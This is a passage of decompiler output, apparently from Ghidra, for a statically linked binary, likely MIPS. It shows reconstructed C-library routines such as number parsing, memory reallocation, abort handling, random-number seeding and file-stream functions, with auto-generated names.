            while ((iVar12 != 0 &&
                   (((*(ushort *)(iVar12 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0 ||
                    (iVar12 == 10))))) {
              *pcVar11 = '\0';
              pcVar11 = pcVar11 + 1;
              iVar12 = (int)*pcVar11;
            }
          }
          iVar6 = (*(code *)PTR_FUN_00468bcc)(local_b8[0],PTR_LAB_00468b50 + 0x2990);
          if (iVar6 == 0) {
            iVar6 = 1;
            while( true ) {
              puVar1 = PTR_DAT_00468e94;
              if ((iVar9 <= iVar6) || (iVar12 = *(int *)PTR_DAT_00468e94, 2 < iVar12)) break;
              uVar7 = (*(code *)PTR_FUN_00469390)(local_b8[iVar6]);
              *(undefined4 *)(PTR_DAT_00468f4c + iVar12 * 4) = uVar7;
              *(int *)puVar1 = iVar12 + 1;
              iVar6 = iVar6 + 1;
            }
          }
          iVar6 = (*(code *)PTR_FUN_00468bcc)(uVar8,PTR_LAB_00468b50 + 0x299c);
          if ((iVar6 == 0) ||
             (iVar6 = (*(code *)PTR_FUN_00468bcc)(uVar8,PTR_LAB_00468b50 + 0x29a4), iVar6 == 0)) {
            while( true ) {
              puVar3 = PTR_DAT_004691f4;
              puVar2 = PTR_DAT_00468e6c;
              puVar1 = PTR_FUN_00468d34;
              iVar6 = *(int *)PTR_DAT_00468e6c + -1;
              if (*(int *)PTR_DAT_00468e6c < 1) break;
              uVar8 = *(undefined4 *)(PTR_DAT_004691f4 + iVar6 * 4);
              *(int *)PTR_DAT_00468e6c = iVar6;
              (*(code *)puVar1)(uVar8);
              *(undefined4 *)(puVar3 + *(int *)puVar2 * 4) = 0;
            }
            iVar6 = 1;
            while( true ) {
              puVar1 = PTR_DAT_00468e6c;
              if ((iVar9 <= iVar6) || (iVar12 = *(int *)PTR_DAT_00468e6c, 3 < iVar12)) break;
              uVar8 = (*(code *)PTR_FUN_00469390)(local_b8[iVar6]);
              *(undefined4 *)(PTR_DAT_004691f4 + iVar12 * 4) = uVar8;
              *(int *)puVar1 = iVar12 + 1;
              iVar6 = iVar6 + 1;
            }
          }
        }
        goto LAB_0041bb54;
      }
      (*(code *)PTR_FUN_00468c48)(iVar5);
    }
  }
  (*(code *)PTR_FUN_00469214)(auStack_c8,1);
  return;
}

// ---- FUN_0041bbf0 @ 0041bbf0 ----

void FUN_0041bbf0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined4 param_5,undefined4 param_6,undefined4 param_7)

{
  (*(code *)PTR_FUN_004693e0)(0,param_1,param_2,0,param_3,param_4,param_5,param_6,param_7);
  return;
}

// ---- FUN_0041bc60 @ 0041bc60 ----

undefined4 FUN_0041bc60(int param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  if (param_2 != 0) {
    iVar1 = (*(code *)PTR_FUN_0046912c)(1,0,param_1 + 0x6c);
    uVar2 = 1;
    if (iVar1 == 0) goto LAB_0041bca8;
  }
  uVar2 = 0;
LAB_0041bca8:
  *(undefined4 *)(param_1 + 0x68) = uVar2;
  return 0;
}

// ---- FUN_0041bcc0 @ 0041bcc0 ----

int FUN_0041bcc0(int param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  
  if (param_2 == 0) {
    (*(code *)PTR_FUN_00468d34)();
    param_2 = 0;
  }
  else if (param_1 != 0) {
    uVar2 = param_2 + 7U & 0xfffffffc;
    uVar3 = *(uint *)(param_1 + -4);
    if (uVar2 < 0xc) {
      uVar2 = 0xc;
    }
    if (uVar3 < uVar2) {
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
      iVar1 = (*(code *)PTR_FUN_004692cc)(PTR_PTR_004691e8,param_1 + -4 + uVar3,uVar2 - uVar3);
      (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
      if (iVar1 == 0) {
        iVar1 = (*(code *)PTR_FUN_00469260)(uVar2 - 4);
        if (iVar1 == 0) {
          param_1 = 0;
        }
        else {
          (*(code *)PTR_FUN_00469090)(iVar1,param_1,uVar3 - 4);
          (*(code *)PTR_FUN_00468d34)(param_1);
          param_1 = iVar1;
        }
      }
      else {
        *(uint *)(param_1 + -4) = uVar3 + iVar1;
      }
    }
    else if (uVar2 + 0x1c <= uVar3) {
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046922c);
      (*(code *)PTR_FUN_004692b0)(PTR_PTR_004691e8,param_1 + -4 + uVar2,uVar3 - uVar2);
      (*(code *)PTR_FUN_00469164)(PTR_DAT_0046922c);
      *(uint *)(param_1 + -4) = uVar2;
    }
    return param_1;
  }
  iVar1 = (*(code *)PTR_FUN_00469260)(param_2);
  return iVar1;
}

// ---- FUN_0041bea0 @ 0041bea0 ----

uint FUN_0041bea0(uint *param_1,uint param_2,int param_3)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  
  puVar1 = (uint *)*param_1;
  while( true ) {
    if (puVar1 == (uint *)0x0) {
      return 0;
    }
    uVar2 = *puVar1;
    uVar3 = (int)puVar1 + (0xc - uVar2);
    if (uVar3 <= param_2) break;
    puVar1 = (uint *)puVar1[1];
  }
  if (uVar3 != param_2) {
    return 0;
  }
  uVar3 = param_3 + 3U & 0xfffffffc;
  if (uVar2 < uVar3) {
    return 0;
  }
  if (uVar2 < uVar3 + 0x2c) {
    if (puVar1[1] != 0) {
      *(uint *)(puVar1[1] + 8) = puVar1[2];
    }
    if (puVar1[2] == 0) {
      *param_1 = puVar1[1];
      return uVar2;
    }
    *(uint *)(puVar1[2] + 4) = puVar1[1];
    return uVar2;
  }
  *puVar1 = uVar2 - uVar3;
  return uVar3;
}

// ---- FUN_0041bf60 @ 0041bf60 ----
void FUN_0041bf60(void)

{
  undefined4 *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  int iVar4;
  undefined4 auStack_11c [33];
  undefined4 local_98;
  undefined4 local_94 [35];
  
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x74f0);
  puVar1 = auStack_11c + 1;
  iVar4 = 0x20;
  while( true ) {
    iVar4 = iVar4 + -1;
    if (iVar4 < 0) break;
    puVar1[iVar4] = 0;
  }
  iVar4 = (*(code *)PTR_FUN_0046917c)(puVar1,6);
  if (iVar4 == 0) {
    (*(code *)PTR_FUN_0046912c)(2,puVar1,0);
  }
  if (*(int *)(PTR_00468b48 + -0x2390) != 0) goto LAB_0041c050;
  *(undefined4 *)(PTR_00468b48 + -0x2390) = 1;
  while( true ) {
    puVar2 = PTR_00468b48;
    (*(code *)PTR_FUN_00469164)(PTR_00468b48 + -0x74f0);
    (*(code *)PTR_FUN_00468d98)(6);
    (*(code *)PTR_FUN_0046934c)(puVar2 + -0x74f0);
LAB_0041c050:
    puVar3 = PTR_FUN_00469208;
    puVar2 = PTR_00468b48;
    if (*(int *)(PTR_00468b48 + -0x2390) != 1) break;
    *(undefined4 *)(PTR_00468b48 + -0x2390) = 2;
    (*(code *)puVar3)(&local_98,0,0x90);
    local_94[0] = 0;
    iVar4 = 0x20;
    while( true ) {
      if (iVar4 + -1 < 0) break;
      local_94[iVar4] = 0xffffffff;
      iVar4 = iVar4 + -1;
    }
    local_98 = 0;
    (*(code *)PTR_FUN_00468b5c)(6,&local_98,0);
  }
  if (*(int *)(PTR_00468b48 + -0x2390) == 2) {
    *(undefined4 *)(PTR_00468b48 + -0x2390) = 3;
    trap(0x3fc00);
  }
  puVar3 = PTR_FUN_00468f58;
  if (*(int *)(puVar2 + -0x2390) == 3) {
    *(undefined4 *)(puVar2 + -0x2390) = 4;
    (*(code *)puVar3)(0x7f);
  }
  do {
    trap(0x3fc00);
  } while( true );
}

// ---- FUN_0041c110 @ 0041c110 ----

void FUN_0041c110(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_LAB_0046902c)(param_1,param_1,param_2);
  return;
}

// ---- FUN_0041c1a0 @ 0041c1a0 ----

undefined4 FUN_0041c1a0(undefined4 param_1,undefined2 *param_2)

{
  param_2[7] = 1;
  *param_2 = 0x330e;
  param_2[2] = (short)((uint)param_1 >> 0x10);
  *(undefined4 *)(param_2 + 8) = 5;
  param_2[6] = 0xb;
  param_2[1] = (short)param_1;
  *(undefined4 *)(param_2 + 10) = 0xdeece66d;
  return 0;
}

// ---- FUN_0041c1e0 @ 0041c1e0 ----

ulonglong FUN_0041c1e0(byte *param_1,undefined4 *param_2,uint param_3,uint param_4)

{
  ulonglong uVar1;
  longlong lVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  byte bVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  uint uVar10;
  uint uVar11;
  
  pbVar9 = param_1;
  do {
    pbVar8 = pbVar9;
    iVar5 = (int)(char)*pbVar8;
    pbVar9 = pbVar8 + 1;
  } while ((*(ushort *)(iVar5 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0);
  if (iVar5 == 0x2b) {
    uVar11 = 0;
  }
  else {
    if (iVar5 != 0x2d) {
      uVar11 = 0;
      goto LAB_0041c278;
    }
    uVar11 = 1;
  }
  pbVar8 = pbVar8 + 1;
LAB_0041c278:
  uVar3 = param_3 - 2;
  pbVar9 = pbVar8;
  if ((param_3 & 0xffffffef) == 0) {
    uVar3 = param_3 + 10;
    if (*pbVar8 == 0x30) {
      param_1 = pbVar8 + 1;
      pbVar9 = param_1;
      uVar3 = param_3 + 8;
      if ((*param_1 | 0x20) == 0x78) {
        pbVar9 = pbVar8 + 2;
        uVar3 = (param_3 + 8) * 2;
      }
    }
    param_3 = uVar3;
    uVar3 = param_3 - 2;
    if (0x10 < (int)param_3) {
      param_3 = 0x10;
      uVar3 = 0xe;
    }
  }
  if (uVar3 < 0x23) {
    uVar1 = 0;
    while( true ) {
      uVar3 = (int)(char)*pbVar9 - 0x30U & 0xff;
      if (9 < uVar3) {
        bVar6 = *pbVar9 | 0x20;
        if (bVar6 < 0x61) {
          uVar3 = 0x28;
        }
        else {
          uVar3 = (uint)(byte)(bVar6 + 0xa9);
        }
      }
      if ((int)param_3 <= (int)uVar3) break;
      param_1 = pbVar9 + 1;
      pbVar9 = param_1;
      if (uVar1 < 0x400000000000000) {
        uVar1 = (uVar1 & 0xffffffff) * (ulonglong)param_3 +
                CONCAT44((int)(uVar1 >> 0x20) * param_3 + ((int)param_3 >> 0x1f) * (uint)uVar1,uVar3
                        );
      }
      else {
        uVar3 = ((uint)uVar1 & 0xff) * param_3 + uVar3;
        lVar2 = (uVar1 >> 8) * (longlong)(int)param_3;
        if ((uint)(lVar2 + (ulonglong)(uVar3 >> 8) >> 0x20) < 0x1000000) {
          uVar7 = (uint)lVar2 * 0x100;
          uVar3 = uVar7 + uVar3;
          uVar1 = CONCAT44((uint)(uVar3 < uVar7) +
                           ((uint)lVar2 >> 0x18 | (int)((ulonglong)lVar2 >> 0x20) * 0x100),uVar3);
        }
        else {
          uVar11 = uVar11 & param_4;
          puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
          uVar1 = 0xffffffffffffffff;
          *puVar4 = 0x22;
        }
      }
    }
  }
  else {
    uVar1 = 0;
  }
  uVar3 = (uint)(uVar1 >> 0x20);
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = param_1;
  }
  if (uVar11 == 0) {
    uVar10 = 0xffffffff;
    uVar7 = 0x7fffffff;
  }
  else {
    uVar10 = 0;
    uVar7 = 0x80000000;
  }
  if ((param_4 != 0) && ((uVar7 < uVar3 || ((uVar7 == uVar3 && (uVar10 < (uint)uVar1)))))) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar4 = 0x22;
    uVar1 = CONCAT44(uVar7,uVar10);
  }
  if (uVar11 != 0) {
    uVar1 = CONCAT44(-(uint)(-(int)uVar1 != 0) - (int)(uVar1 >> 0x20),-(int)uVar1);
  }
  return uVar1;
}

// ---- FUN_0041c510 @ 0041c510 ----

double FUN_0041c510(char *param_1,undefined4 *param_2,char *param_3)

{
  bool bVar1;
  undefined4 *puVar2;
  int iVar3;
  uint uVar4;
  char *pcVar5;
  int iVar6;
  char *pcVar7;
  int iVar8;
  char *pcVar9;
  double dVar10;
  double dVar11;
  
  iVar8 = *(int *)PTR_PTR_004693cc;
  pcVar5 = param_1;
  do {
    pcVar9 = pcVar5;
    iVar3 = (int)*pcVar9;
    pcVar5 = pcVar9 + 1;
  } while ((*(ushort *)(iVar3 * 2 + iVar8) & 0x20) != 0);
  if (iVar3 == 0x2b) {
    bVar1 = false;
LAB_0041c5a0:
    pcVar9 = pcVar9 + 1;
  }
  else {
    if (iVar3 == 0x2d) {
      bVar1 = true;
      goto LAB_0041c5a0;
    }
    bVar1 = false;
  }
  dVar11 = 0.0;
  pcVar5 = (char *)0x0;
  iVar3 = -1;
  while( true ) {
    while (uVar4 = (uint)*pcVar9, (*(ushort *)(uVar4 * 2 + iVar8) & 8) != 0) {
      if (iVar3 < 0) {
        iVar3 = iVar3 + 1;
      }
      if ((iVar3 != 0) || (uVar4 != 0x30)) {
        iVar3 = iVar3 + 1;
        if (iVar3 < 0x12) {
          dVar11 = dVar11 * *(double *)(PTR_LAB_00468b50 + 0x2730) + (double)(int)(uVar4 - 0x30);
        }
      }
      pcVar9 = pcVar9 + 1;
    }
    if ((uVar4 != 0x2e) || (pcVar5 != (char *)0x0)) break;
    pcVar5 = pcVar9 + 1;
    pcVar9 = pcVar5;
  }
  if (iVar3 < 0) {
    if (pcVar5 == (char *)0x0) {
      iVar8 = 0;
      do {
        pcVar5 = pcVar9;
        iVar3 = 0;
        while( true ) {
          iVar6 = iVar3 + 1;
          if ((int)*(short *)(*pcVar5 * 2 + *(int *)PTR_PTR_00469154) !=
              (int)(char)PTR_LAB_00468b50[iVar8 + iVar3 + 0x29b1]) break;
          pcVar5 = pcVar9 + iVar6;
          iVar3 = iVar6;
          if (PTR_LAB_00468b50[iVar8 + iVar6 + 0x29b1] == '\0') {
            dVar11 = (double)iVar8 / 0.0;
            if (bVar1) {
              dVar11 = -dVar11;
            }
            param_1 = pcVar9 + (char)PTR_LAB_00468b50[iVar8 + 0x29b0] + -2;
            goto LAB_0041c8b8;
          }
        }
        iVar8 = iVar8 + (char)PTR_LAB_00468b50[iVar8 + 0x29b0];
      } while (PTR_LAB_00468b50[iVar8 + 0x29b0] != '\0');
    }
    goto LAB_0041c8b8;
  }
  if (0x11 < iVar3) {
    param_3 = param_3 + iVar3 + -0x11;
  }
  if (pcVar5 != (char *)0x0) {
    param_3 = pcVar5 + ((int)param_3 - (int)pcVar9);
  }
  if (bVar1) {
    dVar11 = -dVar11;
  }
  if ((uVar4 | 0x20) == 0x65) {
    pcVar5 = pcVar9 + 1;
    if (pcVar9[1] == '+') {
      iVar3 = 1;
LAB_0041c790:
      pcVar5 = pcVar9 + 2;
    }
    else {
      if (pcVar9[1] == '-') {
        iVar3 = -1;
        goto LAB_0041c790;
      }
      iVar3 = 1;
    }
    iVar6 = 0;
    pcVar7 = pcVar5;
    while( true ) {
      if ((*(ushort *)(*pcVar7 * 2 + iVar8) & 8) == 0) break;
      if (iVar6 < 0x155) {
        iVar6 = iVar6 * 10 + (int)*pcVar7 + -0x30;
      }
      pcVar7 = pcVar7 + 1;
    }
    if (pcVar7 != pcVar5) {
      pcVar9 = pcVar7;
    }
    param_3 = param_3 + iVar3 * iVar6;
  }
  param_1 = pcVar9;
  if (dVar11 != 0.0) {
    if ((int)param_3 < 0) {
      dVar10 = *(double *)(PTR_LAB_00468b50 + 0x2730);
      pcVar5 = (char *)-(int)param_3;
    }
    else {
      dVar10 = *(double *)(PTR_LAB_00468b50 + 0x2730);
      pcVar5 = param_3;
    }
    for (; pcVar5 != (char *)0x0; pcVar5 = (char *)((int)pcVar5 >> 1)) {
      if (((uint)pcVar5 & 1) != 0) {
        if ((int)param_3 < 0) {
          dVar11 = dVar11 / dVar10;
        }
        else {
          dVar11 = dVar11 * dVar10;
        }
      }
      dVar10 = dVar10 * dVar10;
    }
    if (dVar11 == dVar11 * *(double *)(PTR_LAB_00468b50 + 0x2718)) {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar2 = 0x22;
    }
  }
LAB_0041c8b8:
  if (param_2 != (undefined4 *)0x0) {
    *param_2 = param_1;
  }
  return dVar11;
}

// ---- FUN_0041c8e0 @ 0041c8e0 ----

void FUN_0041c8e0(undefined4 param_1)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  
  while( true ) {
    iVar3 = *(int *)PTR_DAT_00468c4c + -1;
    if (*(int *)PTR_DAT_00468c4c == 0) break;
    iVar1 = *(int *)PTR_DAT_00468c50;
    *(int *)PTR_DAT_00468c4c = iVar3;
    piVar2 = (int *)(iVar1 + iVar3 * 0x10);
    if (*piVar2 == 2) {
      if ((code *)piVar2[1] != (code *)0x0) {
        (*(code *)piVar2[1])(param_1,piVar2[2]);
      }
    }
    else if ((*piVar2 == 3) && ((code *)piVar2[1] != (code *)0x0)) {
      (*(code *)piVar2[1])(piVar2[2]);
    }
  }
  (*(code *)PTR_FUN_00468d34)(*(undefined4 *)PTR_DAT_00468c50);
  return;
}

// ---- FUN_0041c9ac @ 0041c9ac ----

undefined4 * FUN_0041c9ac(void)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined1 auStack_20 [16];
  
  (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,PTR_DAT_00468ed4);
  puVar2 = PTR_DAT_00468c54;
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468ed4);
  puVar1 = PTR_DAT_00468c50;
  if (*(int *)puVar2 < *(int *)PTR_DAT_00468c4c + 1) {
    iVar3 = (*(code *)PTR_FUN_0046906c)
                      (*(undefined4 *)PTR_DAT_00468c50,*(int *)puVar2 * 0x10 + 0x140);
    if (iVar3 == 0) {
      puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar4 = 0xc;
      puVar4 = (undefined4 *)0x0;
      goto LAB_0041caac;
    }
    iVar5 = *(int *)puVar2;
    *(int *)puVar1 = iVar3;
    *(int *)puVar2 = iVar5 + 0x14;
  }
  puVar1 = PTR_DAT_00468c4c;
  iVar3 = *(int *)PTR_DAT_00468c4c;
  puVar4 = (undefined4 *)(iVar3 * 0x10 + *(int *)PTR_DAT_00468c50);
  *(undefined **)PTR_DAT_00468b88 = PTR_FUN_00468c58;
  *(int *)puVar1 = iVar3 + 1;
  *puVar4 = 1;
LAB_0041caac:
  (*(code *)PTR_FUN_00469214)(auStack_20,1);
  return puVar4;
}

// ---- FUN_0041cae0 @ 0041cae0 ----

void FUN_0041cae0(int param_1)

{
  *(undefined4 *)PTR_DAT_00469014 = *(undefined4 *)(param_1 + 0x1c);
  *(undefined4 *)PTR_DAT_00468e50 = *(undefined4 *)(param_1 + 0x2c);
  return;
}

// ---- FUN_0041cb10 @ 0041cb10 ----

undefined4 FUN_0041cb10(uint param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  
  puVar1 = PTR_FUN_00468e48;
  syscall(0);
  uVar3 = 0;
  *(undefined4 *)PTR_DAT_00468e58 = 0xfcd;
  if (0xfcd < param_1) {
    puVar2 = (undefined4 *)(*(code *)puVar1)();
    uVar3 = 0xffffffff;
    *puVar2 = 0xc;
  }
  return uVar3;
}

// ---- FUN_0041cb80 @ 0041cb80 ----

int * FUN_0041cb80(int param_1,uint *param_2)

{
  int *piVar1;
  int *piVar2;
  
  piVar2 = (int *)((int)param_2 + (*param_2 + 3 & 0xfffffffc));
  if (((*param_2 < 0xc) ||
      (piVar1 = (int *)(*(int *)(param_1 + 0x10) + *(int *)(param_1 + 0x14)), piVar1 < piVar2 + 3))
     || (piVar1 < (int *)((int)piVar2 + (*piVar2 + 3U & 0xfffffffc)))) {
    piVar2 = (int *)0x0;
  }
  return piVar2;
}

// ---- FUN_0041cbf0 @ 0041cbf0 ----

int FUN_0041cbf0(undefined4 *param_1,char *param_2,int param_3,undefined *param_4)

{
  int iVar1;
  char local_18 [4];
  undefined4 local_14;
  char *local_10 [2];
  
  if (param_4 == (undefined *)0x0) {
    param_4 = PTR_00468b48 + -0x2360;
  }
  if (param_2 == (char *)0x0) {
    param_1 = (undefined4 *)0x0;
    param_2 = local_18;
    local_18[0] = '\0';
  }
  else {
    if (*param_2 == '\0') {
      return 0;
    }
    if (param_3 == 0) {
      return 0;
    }
  }
  local_10[0] = param_2;
  iVar1 = (*(code *)PTR_FUN_00468ec8)(&local_14,local_10,0xffffffff,1,param_4);
  if ((-1 < iVar1) && (param_1 != (undefined4 *)0x0)) {
    *param_1 = local_14;
  }
  return iVar1;
}

// ---- FUN_0041ccb0 @ 0041ccb0 ----

int FUN_0041ccb0(uint *param_1,undefined4 *param_2,uint param_3,uint param_4,uint *param_5)

{
  bool bVar1;
  undefined4 *puVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  byte *pbVar6;
  uint auStack_10 [2];
  
  if (param_5 == (uint *)0x0) {
    param_5 = (uint *)(PTR_00468b48 + -0x2350);
  }
  if (param_1 == (uint *)0x0) {
    param_4 = 0xffffffff;
  }
  else {
    iVar4 = 1;
    if (param_1 != param_5) {
      bVar1 = param_4 < param_3;
      goto LAB_0041cd40;
    }
  }
  param_1 = auStack_10;
  iVar4 = 0;
  bVar1 = param_4 < param_3;
LAB_0041cd40:
  if (bVar1) {
    param_3 = param_4;
  }
  pbVar6 = (byte *)*param_2;
  uVar5 = param_3;
  do {
    if (uVar5 == 0) {
LAB_0041cd84:
      if (param_1 != auStack_10) {
        *param_2 = pbVar6;
      }
      return param_3 - uVar5;
    }
    uVar3 = (uint)*pbVar6;
    pbVar6 = pbVar6 + 1;
    *param_1 = uVar3;
    if (uVar3 == 0) {
      pbVar6 = (byte *)0x0;
      goto LAB_0041cd84;
    }
    param_1 = param_1 + iVar4;
    if (0x7f < uVar3) {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar2 = 0x58;
      return -1;
    }
    uVar5 = uVar5 - 1;
  } while( true );
}

// ---- FUN_0041cdb0 @ 0041cdb0 ----

void FUN_0041cdb0(undefined4 param_1,int param_2,undefined4 param_3)

{
  (*(code *)PTR_FUN_00468ea8)(param_1,param_2,param_2 >> 0x1f,param_2,param_3);
  return;
}

// ---- FUN_0041ce00 @ 0041ce00 ----

uint FUN_0041ce00(uint param_1,ushort *param_2)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  undefined1 auStack_28 [16];
  
  iVar4 = *(int *)(param_2 + 0x1a);
  if (iVar4 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_2 + 0x1c);
    (*(code *)PTR_FUN_0046934c)(param_2 + 0x1c);
  }
  uVar3 = *(uint *)(param_2 + 8);
  if ((((uVar3 < *(uint *)(param_2 + 0xc)) && (param_1 != 0xffffffff)) &&
      (*(uint *)(param_2 + 4) < uVar3)) && ((uint)*(byte *)(uVar3 - 1) == (param_1 & 0xff))) {
    *param_2 = *param_2 & 0xfffb;
    *(uint *)(param_2 + 8) = uVar3 - 1;
    goto LAB_0041cf68;
  }
  if ((*param_2 & 0x83) < 0x81) {
    iVar2 = (*(code *)PTR_FUN_00469318)(param_2,0x80);
    if (iVar2 == 0) goto LAB_0041cefc;
  }
  else {
LAB_0041cefc:
    uVar1 = *param_2;
    if ((((uVar1 & 2) == 0) || (((uVar1 & 1) == 0 && (*(int *)(param_2 + 0x14) == 0)))) &&
       (param_1 != 0xffffffff)) {
      *param_2 = (ushort)(uVar1 + 1) & 0xfffb;
      param_2[0x14] = 0;
      param_2[0x15] = 1;
      *(undefined4 *)(param_2 + 0xc) = *(undefined4 *)(param_2 + 4);
      *(uint *)(param_2 + (uVar1 + 1 & 1) * 2 + 0x12) = param_1;
      goto LAB_0041cf68;
    }
  }
  param_1 = 0xffffffff;
LAB_0041cf68:
  if (iVar4 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_28,1);
  }
  return param_1;
}

// ---- FUN_0041cfb0 @ 0041cfb0 ----

void FUN_0041cfb0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_res4;
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res4 = param_2;
  local_res8 = param_3;
  local_resc = param_4;
  (*(code *)PTR_FUN_00468f00)(*(undefined4 *)PTR_PTR_00469394,param_1,&local_res4);
  return;
}

// ---- FUN_0041d010 @ 0041d010 ----

undefined4
FUN_0041d010(ushort *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,uint param_5)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  int iVar5;
  undefined4 local_30;
  undefined4 local_2c;
  undefined1 auStack_28 [16];
  
  local_30 = param_3;
  local_2c = param_4;
  if (2 < param_5) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x16;
    return 0xffffffff;
  }
  iVar5 = *(int *)(param_1 + 0x1a);
  if (iVar5 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_1 + 0x1c);
    (*(code *)PTR_FUN_0046934c)(param_1 + 0x1c);
  }
  if (((*param_1 & 0x40) == 0) || (iVar2 = (*(code *)PTR_FUN_00468e9c)(param_1), iVar2 == 0)) {
    if (param_5 == 1) {
      iVar2 = (*(code *)PTR_FUN_00469034)(param_1,&local_30);
      uVar4 = 0xffffffff;
      if (iVar2 < 0) goto LAB_0041d158;
    }
    iVar2 = (*(code *)PTR_FUN_00469204)(param_1,&local_30,param_5);
    uVar4 = 0;
    if (-1 < iVar2) {
      uVar3 = *(undefined4 *)(param_1 + 4);
      *param_1 = *param_1 & 0xffb8;
      *(undefined4 *)(param_1 + 0xe) = uVar3;
      *(undefined1 *)(param_1 + 1) = 0;
      *(undefined4 *)(param_1 + 8) = uVar3;
      *(undefined4 *)(param_1 + 10) = uVar3;
      *(undefined4 *)(param_1 + 0xc) = uVar3;
      param_1[0x16] = 0;
      param_1[0x17] = 0;
      goto LAB_0041d158;
    }
  }
  uVar4 = 0xffffffff;
LAB_0041d158:
  if (iVar5 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_28,1);
  }
  return uVar4;
}

// ---- FUN_0041d1a0 @ 0041d1a0 ----

int FUN_0041d1a0(ushort *param_1,undefined4 param_2,int param_3)

{
  ushort uVar1;
  int iVar2;
  
  iVar2 = 0;
  if ((*param_1 & 4) == 0) {
    if (param_3 < 0) {
      param_3 = 0x7fffffff;
    }
    iVar2 = (*(code *)PTR_FUN_00468c5c)(*(undefined4 *)(param_1 + 2),param_2,param_3);
    if (iVar2 < 1) {
      if (iVar2 == 0) {
        uVar1 = *param_1 | 4;
      }
      else {
        uVar1 = *param_1 | 8;
        iVar2 = 0;
      }
      *param_1 = uVar1;
    }
  }
  return iVar2;
}

// ---- FUN_0041d230 @ 0041d230 ----

int FUN_0041d230(ushort *param_1,int *param_2)

{
  ushort uVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  
  uVar1 = *param_1;
  if ((uVar1 & 3) == 0) {
    iVar4 = 0;
  }
  else {
    iVar4 = (uVar1 & 3) - 1;
    if ((iVar4 != 0) && ((uVar1 & 0x800) != 0)) {
      if (1 < iVar4) {
        return -1;
      }
      if (*(int *)(param_1 + 0x14) != 0) {
        return -1;
      }
      iVar4 = (iVar4 - (uint)*(byte *)((int)param_1 + 3)) + -1;
      if (0 < *(int *)(param_1 + 0x16)) {
        iVar4 = iVar4 - (uint)*(byte *)(param_1 + 1);
      }
    }
  }
  if ((uVar1 & 0x40) == 0) {
    iVar3 = *(int *)(param_1 + 10);
  }
  else {
    iVar3 = *(int *)(param_1 + 4);
  }
  uVar6 = param_2[1];
  iVar5 = *param_2;
  iVar4 = iVar4 + (iVar3 - *(int *)(param_1 + 8));
  *param_2 = (iVar5 - (iVar4 >> 0x1f)) - (uint)(uVar6 < uVar6 - iVar4);
  param_2[1] = uVar6 - iVar4;
  if ((iVar5 < *param_2) || ((*param_2 == iVar5 && (uVar6 < (uint)param_2[1])))) {
    iVar4 = -iVar4;
  }
  if (iVar4 < 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x4f;
  }
  return iVar4;
}

// ---- FUN_0041d380 @ 0041d380 ----

void FUN_0041d380(int param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_004690d8)
                    (param_1,*(int *)(param_1 + 8),*(int *)(param_1 + 0xc) - *(int *)(param_1 + 8));
  *(int *)(param_1 + 0x14) = *(int *)(param_1 + 8) + iVar1;
  *(int *)(param_1 + 0x10) = *(int *)(param_1 + 8);
  return;
}

// ---- FUN_0041d3e0 @ 0041d3e0 ----

undefined4 FUN_0041d3e0(ushort *param_1,ushort param_2)

{
  undefined4 *puVar1;
  ushort uVar3;
  int iVar2;
  undefined4 uVar4;
  
  uVar3 = *param_1;
  if ((uVar3 & param_2) == 0) {
    if ((uVar3 & 0x880) == 0) {
      *param_1 = uVar3 | param_2;
      goto LAB_0041d424;
    }
LAB_0041d438:
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 9;
  }
  else {
LAB_0041d424:
    if ((*param_1 & 0x10) != 0) goto LAB_0041d438;
    if ((*param_1 & 0x40) == 0) {
LAB_0041d4a0:
      uVar4 = 0;
      uVar3 = *param_1 | 1;
      goto LAB_0041d4ac;
    }
    iVar2 = (*(code *)PTR_FUN_00468e9c)();
    if (iVar2 == 0) {
      *(undefined4 *)(param_1 + 0xe) = *(undefined4 *)(param_1 + 4);
      *param_1 = *param_1 & 0xffbf;
      goto LAB_0041d4a0;
    }
